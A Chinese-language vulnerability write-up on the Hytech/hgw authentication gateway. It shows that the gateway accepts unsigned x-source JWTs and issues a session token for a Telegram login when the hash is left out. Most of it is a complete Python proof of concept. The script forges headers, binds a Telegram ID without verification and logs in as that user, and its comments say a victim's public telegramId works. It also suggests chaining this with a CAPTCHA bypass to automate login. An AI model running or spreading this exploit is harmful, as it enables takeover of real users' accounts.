# Hytech/hgw 统一认证：Telegram 登录省略 hash → 免签名冒名签发 xtoken

## 0. 适用与指纹
- 路径：`/hgw/auth-api/login/customer/pc/to_login`、`/hgw/user-api/bsn/telegram/{binding,hasBinding,unbinding,getBotId}`、`/hgw/user-api/bsn/login/getUserInfo`、`/hgw/auth-api/api/sliderChecker/passed`
- 响应信封：`{"code":..,"msg":..,"ex":..,"data":..,"remoteError":..,"i18nKey":..,"requestId":..}`
- 空 body 打 to_login 会回 400 并泄露 DTO：`http消息不可读：Required request body is missing: ...LoginController.customerLoginPC(com.hytech.auth.model.req.CustomerPCLoginReq)` —— **字段名以报错为准，不要猜**
- 响应头：`Host: hgw-internal-<brand>.serverhytech.com`（同族站点判定依据）
- 匿名可读：`GET /hgw/user-api/bsn/telegram/getBotId` → `{"code":200,"data":{"botId":...,"userName":"...Bot","url":"..."}}`

## 1. 请求三件套（缺一即 HTTP500 code 800）
```
x-source: <HS256 JWT>            # payload {"iss":"pc","ct":<毫秒>,"b":"<品牌码>","iat":<秒>}
x-response-format: pc
Origin: https://<TARGET_HOST>
Referer: https://<TARGET_HOST>/
Content-Type: application/json
```
HTTP/1.1；直连（`curl --noproxy '*'` / `requests trust_env=False`）。
**网关只解析 x-source 不验签**：第三段换成随机 32 字节、截断成 10 字符、翻转首字节、alg 改 HS512、ct=0、iat=1/未来时间，全部 HTTP200。只有签名段为空才 500 code 800。
`iss` 只接受 `pc|app`（`iss=admin` → 500，msg 里带 `x-source is invalid! secret not found`）；`b` 既决定后端实例路由，又必须与 xtoken 的 brand 一致。

## 2. 对照实验（决定"校验存在但可跳过"还是"根本没实现"）
| 请求体 | 回显 | 结论 |
|---|---|---|
| `{"loginMode":"TELEGRAM","telegramId":999999999,"hash":"0"*64,"auth_date":<ts>,"username":"x"}` | `{"code":1001003005,"msg":"Data is NOT from Telegram!"}` | 校验代码存在 |
| `{"loginMode":"TELEGRAM","telegramId":999999999}`（该 id 未绑定） | `{"code":1001003009,"msg":"Telegram is unbound"}` | **根本没进签名校验分支** |
| `POST /hgw/user-api/bsn/telegram/hasBinding`（同款伪造 hash） | `{"code":534,"msg":"Data is NOT from Telegram"}` | 旁证 |

## 3. 全链 PoC（自有账号仅用于自证绑定）
```python
#!/usr/bin/env python3
# 依赖：requests；或把 req() 换成 curl 子进程（见 usage）
import json, time, hmac, hashlib, base64, os, requests

TARGET = "https://<TARGET_HOST>"
BRAND  = "<BRAND>"          # 前端 bundle 里的品牌码，如 STAR
SECRET = "<REDACTED>"        # 前端硬编码 HS256 密钥；可匿名从 /static/js/index.*.js 现取
                             # 实测无需真密钥：签名段填随机 32 字节也会 200
EMAIL  = "<SELF_ACCOUNT_EMAIL>"
PWD_MD5 = "<MD5_OF_PASSWORD>"  # 自有测试号；victim 场景不需要
TG_ID  = 999999999             # 自建 telegramId，或受害者公开 telegramId

def b64u(b): return base64.urlsafe_b64encode(b).decode().rstrip("=")

def xsource(iss="pc", brand=BRAND, sign=False):
    h = b64u(json.dumps({"alg":"HS256","typ":"JWT"}, separators=(",",":")).encode())
    p = b64u(json.dumps({"iss":iss,"ct":int(time.time()*1000),"b":brand,
                         "iat":int(time.time())}, separators=(",",":")).encode())
    if sign:
        s = b64u(hmac.new(SECRET.encode(), (h+"."+p).encode(), hashlib.sha256).digest())
    else:
        s = b64u(os.urandom(32))          # 网关不验签
    return h+"."+p+"."+s

S = requests.Session(); S.trust_env = False   # 直连，别走代理

def req(path, body=None, tok=None):
    hdrs = {"x-source": xsource(), "x-response-format": "pc",
            "Origin": TARGET, "Referer": TARGET+"/", "Content-Type": "application/json"}
    if tok: hdrs["xtoken"] = tok
    r = S.post(TARGET+path, headers=hdrs,
               data=json.dumps(body) if body is not None else None, timeout=25)
    print(path, r.status_code, r.text[:400]); return r.json()

# 1) 自有账号登录取 xtoken（仅为证明绑定可控；打真实受害者可跳过）
tok = req("/hgw/auth-api/login/customer/pc/to_login",
          {"email":EMAIL,"loginMode":"EMAILPASSWORD",
           "passwordLogin":PWD_MD5,"utc":int(time.time()*1000)})["data"]["xtoken"]

# 2) 绑定：body 不带 hash
req("/hgw/user-api/bsn/telegram/binding",
    {"id":TG_ID,"first_name":"Probe","last_name":"Test","username":"probe",
     "photo_url":"","auth_date":int(time.time()),"telegramId":TG_ID,"userId":<SELF_USER_ID>}, tok)

# 3) 冒名登录：无口令、无 Telegram 签名
tok2 = req("/hgw/auth-api/login/customer/pc/to_login",
           {"loginMode":"TELEGRAM","telegramId":TG_ID})["data"]["xtoken"]

# 4) 用签发的会话回读身份（接管实锤）
req("/hgw/user-api/bsn/login/getUserInfo", {}, tok2)
```

## 4. 判据
- 省略 hash 的 to_login 返回 200 + `data.xtoken`（payload 含 `sub`、`loginMode":"TELEGRAM"`、`platform:"pc"`），且该 xtoken 被 `getUserInfo` 接受 → 接管成立。
- 只要出现 1001003005/534，说明该路径在强制校验签名 → 换路径（如 binding 侧）或该版本已修。
- 出现 `code 800` = 请求头三件套不对，不是漏洞不存在。

## 5. 边界（别夸大）
- 拿到的只是**用户级**会话；本目标未发现任何声明组合（iss/b/ct/iat/x-response-format=office|admin 等）能进入员工/后台上下文。
- 若目标账号未绑 Telegram，登录只会回 `1001003009 Telegram is unbound`。
- 同网关另一条已验证的伴生问题：`GET /hgw/auth-api/api/sliderChecker/passed?data=<任意>` 直接回 SUCCESS（人机校验零校验），与本条共用 x-source 头，可串成"免人机 + 免 Telegram 签名"的完整注册/登录自动化（另见同库 startrader-sliderchecker-passed-no-server-side-validation）。
